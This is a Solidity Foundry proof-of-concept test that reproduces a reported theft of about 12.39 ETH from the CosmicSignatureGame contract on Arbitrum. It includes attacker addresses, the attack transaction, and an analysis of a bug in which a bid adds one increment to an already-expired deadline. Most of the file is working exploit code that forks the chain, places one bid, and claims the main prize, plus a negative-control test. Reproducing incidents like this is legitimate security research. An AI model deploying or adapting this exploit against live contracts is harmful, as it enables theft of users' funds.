// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";

// CosmicSignatureGame stale-deadline main-prize theft PoC (Arbitrum One, 2026-12-17). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive. Every
// protocol call is a typed call on the real forked CosmicSignatureGame proxy in the snapshot: one
// ordinary ETH bid, then the main-prize claim. The only cheats are vm.deal (bid seed), vm.etch
// (benign Arbitrum precompile stub so the forked victim runs) and vm.warp (negative control only).
//
// @KeyInfo - Total Lost : ~12.39 ETH (main prize 13.982973931727342145 ETH out, minus the 1.595618610370709239 ETH bid in)
// Attacker EOA    : 0x194ed91aF11A0884bcd0ae8B66bF75572726f7FC
// Attack Contract : 0xe89bFcdE839b8DB3dA7A9a637cc78f3a0ad93C59 (deployed inside the exploit tx; bids then claims in its constructor)
// Vulnerable      : 0x6a714Ae7B5b6eA520F6BCA23d2E609C4Fd5863F2 (CosmicSignatureGame proxy, impl CosmicSignatureGameV3 0xc1b97E1b0baC86248653B18706dbC5c8898c5c06)
// Attack Tx       : https://arbiscan.io/tx/0x4316456f1cd6a3ec9cc52c7360f9d7641ef55f15debaf07774498da975529f28 (block 534012455)
// SlowMist alert  : https://x.com/SlowMist_Team/status/2133411401456853314
// Chain           : Arbitrum One, fork at block 534012454 (one block before the exploit tx)
//
// @Analysis
// CosmicSignatureGame is a last-bidder game: each ETH bid extends a deadline (mainPrizeTime), and once the
// deadline has passed the last bidder may call claimMainPrize() to take a percentage of the whole contract
// balance as the main ETH prize.
//
// A bid is supposed to keep the round alive by pushing the deadline forward. But the extension is additive off
// the stored value, not rebased to now. In CosmicSignatureGameV3._bidCommon (BiddingV2Base), when a round
// already has a last bidder the bid path calls _extendMainPrizeTime(), which is just:
//     mainPrizeTime += getMainPrizeTimeIncrement();
// There is no `mainPrizeTime = max(mainPrizeTime, block.timestamp) + increment` rebase, and no post-bid check
// that mainPrizeTime > block.timestamp. So if a round's deadline has already elapsed and nobody has claimed, a
// single bid only adds one increment to an already-past timestamp. When the elapsed overshoot is larger than
// one increment, the deadline stays in the past even after the bid.
//
// claimMainPrize()'s last-bidder gate (MainPrizeV2Base) only checks the lower bound:
//     if ( ! (block.timestamp >= mainPrizeTime) ) revert MainPrizeEarlyClaim(...);
// There is no upper bound and nothing that invalidates a stale deadline. So the attacker becomes the last bidder
// with a deadline that is still in the past and claims the main prize in the same transaction. bidWithEth and
// claimMainPrize are both public and payable/external with no role or whitelist.

address constant GAME = 0x6a714Ae7B5b6eA520F6BCA23d2E609C4Fd5863F2; // CosmicSignatureGame proxy (impl CosmicSignatureGameV3)

interface ICosmicSignatureGame {
    function bidWithEth(
        int256 randomWalkNftId_,
        string calldata message_,
        uint256 bidCstRewardAmountMinLimit_
    ) external payable;
    function claimMainPrize() external;
    function getNextEthBidPrice() external view returns (uint256);
    function getMainEthPrizeAmount() external view returns (uint256);
    function getMainPrizeTimeIncrement() external view returns (uint256);
    function mainPrizeTime() external view returns (uint256);
    function getDurationUntilMainPrize() external view returns (int256);
    function lastBidderAddress() external view returns (address);
    function roundNum() external view returns (uint256);
}

contract CosmicSignatureGame_exp is Test {
    ICosmicSignatureGame internal game = ICosmicSignatureGame(GAME);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 534_012_454); // one block before the exploit tx

        // The exploit itself (bid off an expired deadline, then claim the main ETH prize) depends only on
        // block.timestamp (the claim gate) and the contract balance. But claimMainPrize() also runs an
        // INCIDENTAL staker raffle that distributes extra NFT/CST prizes to random RandomWalk-NFT stakers.
        // That raffle seeds its randomness (RandomNumberHelpers.generateRandomNumberSeed) off block.number,
        // blockhash(block.number - 1), block.basefee and the Arbitrum ArbSys/ArbGasInfo precompiles. None of
        // those affect the attacker's main prize, but if the raffle selects a staker whose storage is not in
        // the offline snapshot it reverts (minting to address(0)). The three env settings below pin that
        // incidental randomness to a single deterministic value so the SAME snapshot reproduces the claim both
        // here and in the cheatcode-free Playground (which runs on a plain EVM: block.number/timestamp set by
        // config, basefee 7, blockhash 0, ArbSys stubbed via code override). The exploit, the 12.39 ETH net
        // profit and the stale-deadline bug are reproduced exactly; only the raffle winners differ from the
        // original tx (which used the live basefee/blockhash).

        // (1) block.number: ArbSys/ArbGasInfo are stubbed to return block.number, so pin it. 26646803 is the
        //     real L1 block number the tx executed under (Arbitrum's EVM block.number is the L1 number).
        vm.roll(26_646_803);
        // (2) block.basefee: match the Playground's plain-EVM default so the raffle seed is identical there.
        vm.fee(7);
        // (3) blockhash(block.number - 1): anvil has only the fork block; pin it to 0, the plain-EVM value.
        vm.setBlockhash(26_646_802, bytes32(0));

        // Arbitrum's ArbSys (0x64) and ArbGasInfo (0x6C) are node-native precompiles. On a plain EVM their
        // on-chain 0xFE marker bytecode burns all gas, so the game's precompile calls would fail. Etch a benign
        // stub that returns block.number (the same one-word answer the Playground supplies via a code override),
        // so the forked victim runs identically in both environments. This touches no game state or the prize.
        bytes memory stub = type(ArbPrecompileStub).runtimeCode;
        vm.etch(address(0x64), stub);
        vm.etch(address(0x6C), stub);
    }

    function testExploit() public {
        // ---- Precondition: the round's deadline has already expired on the live, unmodified state. ----
        int256 durationBefore = game.getDurationUntilMainPrize();
        uint256 mainPrizeTimeBefore = game.mainPrizeTime();
        assertLt(durationBefore, int256(0), "round deadline should already be in the past");
        assertLt(mainPrizeTimeBefore, block.timestamp, "mainPrizeTime should be below block.timestamp");
        assertTrue(game.lastBidderAddress() != address(this), "attacker is not the last bidder yet");

        uint256 gameBalBefore = GAME.balance;

        // ---- Step 1: one ordinary ETH bid. Becomes the last bidder. ----
        // Seed exactly the bid as the attacker's own working capital (the on-chain attacker self-funded the same
        // amount). It is spent into the pool and recovered many times over by the prize, not borrowed ammo.
        uint256 bidPrice = game.getNextEthBidPrice();
        uint256 seed = bidPrice;
        vm.deal(address(this), seed);
        game.bidWithEth{value: bidPrice}(-1, "", 0);

        // The bug: a bid off an already-expired deadline only adds one increment, so the deadline is STILL past.
        uint256 mainPrizeTimeAfterBid = game.mainPrizeTime();
        assertEq(game.lastBidderAddress(), address(this), "attacker is now the last bidder");
        assertLe(mainPrizeTimeAfterBid, block.timestamp, "deadline still expired after the bid -> claimable now");
        assertLt(game.getDurationUntilMainPrize(), int256(0), "still past the deadline after bidding");

        // ---- Step 2: claim the main prize in the same transaction. ----
        uint256 prizeExpected = game.getMainEthPrizeAmount();
        game.claimMainPrize();

        uint256 attackerBalAfter = address(this).balance;
        uint256 gameBalAfter = GAME.balance;

        emit log_named_decimal_uint("bid paid         (ETH)", bidPrice, 18);
        emit log_named_decimal_uint("main prize taken (ETH)", prizeExpected, 18);
        emit log_named_decimal_uint("game balance drop(ETH)", gameBalBefore - gameBalAfter, 18);

        // The bid is fully consumed into the pool and the full main prize is received, so the final balance is
        // the prize and the net is prize minus the seeded bid.
        assertApproxEqAbs(attackerBalAfter, prizeExpected, 1, "final balance equals the main prize taken");
        assertGt(prizeExpected, bidPrice, "prize taken exceeds the bid paid");

        uint256 netProfit = attackerBalAfter - seed;
        emit log_named_decimal_uint("NET PROFIT       (ETH)", netProfit, 18);
        assertGt(netProfit, 0, "attacker ended with more ETH than it put in");
        assertGe(netProfit, 12 ether, "net profit is on the order of the reported ~12.39 ETH loss");
    }

    // Negative control: the SAME bid-then-claim sequence, but from a state where the round's deadline is stale by
    // LESS than one time increment. We vm.warp block.timestamp back to just past the stored deadline (overshoot <
    // one increment) instead of the real +3862s overshoot. The single bid now adds one full increment and pushes
    // mainPrizeTime INTO THE FUTURE, so claimMainPrize() reverts with the early-claim gate and the attacker nets a
    // loss of the bid. This isolates the bug: the prize is claimable only because the real overshoot (3862s)
    // exceeded one increment (3709s); shrink the overshoot below one increment and the same path cannot profit.
    function testControl_SmallOvershootClaimReverts() public {
        uint256 mainPrizeTimeBefore = game.mainPrizeTime();
        uint256 incr = game.getMainPrizeTimeIncrement();

        // Expire the round by only half an increment (well below one full increment).
        vm.warp(mainPrizeTimeBefore + incr / 2);
        assertLt(game.getDurationUntilMainPrize(), int256(0), "control: round is still expired at warp time");

        uint256 bidPrice = game.getNextEthBidPrice();
        vm.deal(address(this), bidPrice);
        uint256 balBefore = address(this).balance;
        game.bidWithEth{value: bidPrice}(-1, "", 0);

        // The single bid pushed the deadline past now, exactly as a correct rebase would: not claimable.
        assertEq(game.lastBidderAddress(), address(this), "control: attacker is the last bidder");
        assertGt(game.getDurationUntilMainPrize(), int256(0), "control: deadline is now in the FUTURE after the bid");

        vm.expectRevert();
        game.claimMainPrize();

        // No prize taken; the attacker is out the bid it paid in.
        assertLt(address(this).balance, balBefore, "control: attacker loses the bid, no prize");
    }

    // Accept the main ETH prize paid directly by the game, and any CosmicSignature NFT minted to the winner.
    receive() external payable {}

    function onERC721Received(
        address,
        address,
        uint256,
        bytes calldata
    ) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

// Minimal stand-in for the Arbitrum ArbSys / ArbGasInfo precompiles on a plain EVM fork. Every ArbSys/ArbGasInfo
// getter the game calls (arbBlockNumber, arbBlockHash, getGasBacklog, getL1PricingUnitsSinceUpdate) returns a
// single word, so one 32-byte answer satisfies all of them. Used only to let the forked victim execute.
contract ArbPrecompileStub {
    fallback() external {
        assembly {
            mstore(0x00, number())
            return(0x00, 0x20)
        }
    }
}
